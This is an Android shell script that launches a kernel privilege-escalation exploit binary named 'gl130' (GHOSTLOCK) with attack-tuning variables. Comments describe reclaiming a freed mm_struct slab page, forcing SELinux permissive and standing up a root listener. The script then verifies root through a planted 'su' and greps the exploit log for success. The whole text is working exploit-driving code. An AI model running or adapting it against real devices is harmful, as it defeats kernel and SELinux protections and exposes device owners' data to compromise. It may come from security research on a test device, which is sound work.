#!/system/bin/sh
# BFU root + instrumentation pass for gl130.
#
# Shape: the BFU-proven default (PRESTEAL unset = mode 1 = hold-through),
# FLUSH default.  FORCE_W1 because an earlier run may have left SELinux
# permissive.  We want the root listener up so the *next* commands can run
# /proc/kpageflags, /proc/pagetypeinfo and /proc/buddyinfo, none of which a
# uid-2000 shell can read -- they are the only ground truth for whether the
# freed mm_struct slab page was actually reclaimed by us.
cd /data/local/tmp || exit 1
L=/data/local/tmp/bfuroot_$$.log
rm -f "$L" su glroot.sock glroot.info
(GHOSTLOCK_CE=locked GHOSTLOCK_TASK_LEAK=1 GHOSTLOCK_MAX_ATTEMPTS=2 \
 GHOSTLOCK_W2_SECOND=realcred GHOSTLOCK_FORCE_W1=1 \
 GHOSTLOCK_CHILD_EXIT_SECS=60 nohup ./gl130 >>"$L" 2>&1 </dev/null &)
sleep 55
echo "L=$L"
echo "rootprocs=$(ps -A -o USER,NAME 2>/dev/null | grep -c '^root *gl')"
echo "rootprobe=[$(./su -c 'echo ROOT-OK' </dev/null 2>/dev/null | tail -1)]"
grep -aE 'state |geometry|reclaim:|route won|child is root|doors open|SELinux permissive|enforce=' "$L" 2>/dev/null | tail -10
